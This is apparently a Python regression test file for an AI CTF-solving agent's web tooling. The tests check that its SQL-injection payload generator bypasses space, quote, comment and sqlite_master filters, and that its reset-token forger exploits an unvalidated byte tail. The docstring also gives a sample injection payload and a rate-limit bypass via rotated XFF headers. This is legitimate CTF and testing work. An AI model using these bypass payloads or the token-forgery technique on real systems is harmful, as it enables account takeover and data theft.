"""2026-11-10 第七轮：EasyShop 无空格/无引号注入 + 墨记令牌伪造 的回归测试。

## 这两题是「看了 hint 才解出」的

- EasyShop（630 分）：登录忽略密码 + `/api/products/{id}/like` 表达式注入。
  受限条件极强：无空格、无引号、`sqlite_master` 被过滤、`--` 注释被过滤。
  正解形态是 `((SELECT(COUNT(1))FROM(secret_flag))>0)` —— 括号代替空格，
  `pragma_table_list` 代替 `sqlite_master`，`char()` 代替引号。
- 墨记（540 分）：`resetToken = base64url(uint32 uid || uint32 exp || 8 任意字节)`，
  尾部 8 字节完全不校验 → 可离线伪造任意 uid。另有按 XFF 的限流需轮换绕过。

## 本组测试锁什么

1. `sqlchain --paren-blocked` 生成的 SQL **必须能在真实 SQLite 上执行**
   （早期版本用正则改写括号，产出 `(SELECT(COUNT(1)(FROM(x)>0)))` 这种废语法）；
2. 无引号场景必须给出 `char()` 变体、`sqlite_master` 必须给出 pragma 替代；
3. `tokenforge forge` 产出的令牌必须与参考解**逐字节一致**；
4. `inspect` 要能从长度推断出布局，`mutate` 要能定位校验边界。
"""
from __future__ import annotations

import base64
import sqlite3
import struct
import subprocess
import sys
import time
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
SQLCHAIN = REPO / "tools" / "webprobe" / "sqlchain.py"
TOKENFORGE = REPO / "tools" / "webprobe" / "tokenforge.py"
sys.path.insert(0, str(REPO / "tools" / "webprobe"))


def _run(script: Path, *args: str, timeout: int = 60) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(script), *args],
                          capture_output=True, text=True, timeout=timeout)


class TestParenBlockedPayloads:
    """括号注入候选：语法正确性是硬要求。"""

    @staticmethod
    def _payloads(db: str = "sqlite") -> dict:
        import sqlchain

        return dict(sqlchain.payloads_paren(db, quote_blocked=False))

    def test_generates_payloads(self):
        p = self._payloads()
        assert p, "没有生成任何 payload"
        assert "bool-true" in p and "bool-false" in p

    def test_no_payload_contains_space_or_comment(self):
        """无空格模式下绝不能出现空格 / -- / 注释符。"""
        for name, p in self._payloads().items():
            if name == "like-or-1":      # 字符串型候选，不适用此约束
                continue
            assert " " not in p.strip(), f"{name} 含空格: {p}"
            assert "--" not in p, f"{name} 含注释符: {p}"
            assert "/*" not in p, f"{name} 含块注释: {p}"

    def test_syntax_executable_on_real_sqlite(self):
        """核心断言：每个 payload 都必须在真实 SQLite 上跑通。"""
        con = sqlite3.connect(":memory:")
        con.execute("CREATE TABLE secret_flag(flag TEXT)")
        con.execute("INSERT INTO secret_flag VALUES('flag{abc}')")
        con.execute("CREATE TABLE likes(product_id INT, n INT)")
        con.execute("INSERT INTO likes VALUES(1,3)")

        p = self._payloads()
        broken = []
        for name in ("bool-true", "bool-false", "count-master", "table-list-alt",
                     "ord-gt", "len-gt"):
            if name not in p:
                continue
            expr = p[name].replace("{T}", "secret_flag").replace(
                "{C}", "flag").replace("{M}", "100")
            sql = f"SELECT COUNT(1) FROM likes WHERE product_id = {expr}"
            try:
                con.execute(sql).fetchone()
            except Exception as e:
                broken.append((name, str(e), expr))
        assert not broken, f"语法错误: {broken[:2]}"

    def test_bool_pair_differs(self):
        """true/false 两条必须给出相反结果，否则无法做侧信道校准。"""
        con = sqlite3.connect(":memory:")
        p = self._payloads()
        def val(expr):
            return con.execute(
                f"SELECT COUNT(1) FROM (SELECT 1) WHERE {expr}").fetchone()[0]
        assert bool(val(p["bool-true"])) is True
        assert bool(val(p["bool-false"])) is False

    def test_pragma_alternative_present(self):
        """`sqlite_master` 常被关键字过滤，必须给出 pragma_table_list 替代。"""
        p = self._payloads()
        joined = " ".join(p.values())
        assert "pragma_table_list" in joined

    def test_char_variant_when_quote_blocked(self):
        """无引号时必须有 char() 构造串的变体。"""
        p = self._payloads()
        assert any("char(" in v for v in p.values()), "缺少 char() 变体"

    def test_cli_paren_blocked_flag(self):
        r = _run(SQLCHAIN, "payloads", "--db", "sqlite", "--paren-blocked")
        assert "paren_blocked=True" in r.stdout
        assert "pragma_table_list" in r.stdout


class TestTokenForge:
    """令牌伪造：必须与参考解逐字节一致。"""

    def test_selftest_passes(self):
        r = _run(TOKENFORGE, "--selftest")
        assert r.returncode == 0, r.stdout + r.stderr
        assert "全部通过" in r.stdout

    def test_matches_reference_solution_bytes(self):
        """墨记参考解的手工写法 vs 工具写法，必须完全一致。"""
        import tokenforge as T

        uid = 7
        exp = int((time.time() * 1000 + 300000) // 65536) & 0xFFFFFFFF
        ref = base64.urlsafe_b64encode(
            struct.pack(">II", uid, exp) + b"\x00" * 8).decode().rstrip("=")

        got = T.forge_token(uid, layout="uid32,exp32,rand8", tick_div=65536)
        assert got["ok"] is True
        a, b = T.b64d(ref), T.b64d(got["token"])
        assert a[:8] == b[:8], "uid/exp 段不一致"
        assert a[8:] == b[8:], "尾部填充不一致"

    def test_uid_written_big_endian(self):
        import tokenforge as T

        got = T.forge_token(7)
        raw = T.b64d(got["token"])
        assert struct.unpack(">I", raw[:4])[0] == 7

    def test_inspect_detects_layout(self):
        import tokenforge as T

        got = T.forge_token(7)
        ins = T.inspect(got["token"])
        assert ins["bytes"] == 16
        names = [m["layout"] for m in ins["layouts"]]
        assert "uid32,exp32,rand8" in names

    def test_b64_roundtrip_without_padding(self):
        import tokenforge as T

        payload = struct.pack(">II", 7, 12345) + b"\x00" * 8
        tok = T.b64e(payload, True)
        assert "=" not in tok
        assert T.b64d(tok) == payload

    def test_acceptance_heuristic(self):
        import tokenforge as T

        assert T._accepted(200, '{"ok":true}') is True
        assert T._accepted(200, '{"error":"invalid token"}') is False
        assert T._accepted(403, "forbidden") is False
        assert T._accepted(200, "令牌已过期") is False


class TestRoutesRegistered:
    def test_tokenforge_in_index(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.capability_index import capability_index

        assert "tools/webprobe/tokenforge.py" in capability_index()

    def test_sqlchain_route_mentions_paren(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.capability_index import capability_index

        idx = capability_index()
        assert "sqlchain.py" in idx

    def test_workers_see_tokenforge(self):
        sys.path.insert(0, str(REPO / "backend"))
        from ctfagent.agents.prompts import build_subagents

        j = "\n".join((c.get("prompt") or "") for c in build_subagents("flag").values())
        assert "tokenforge.py" in j
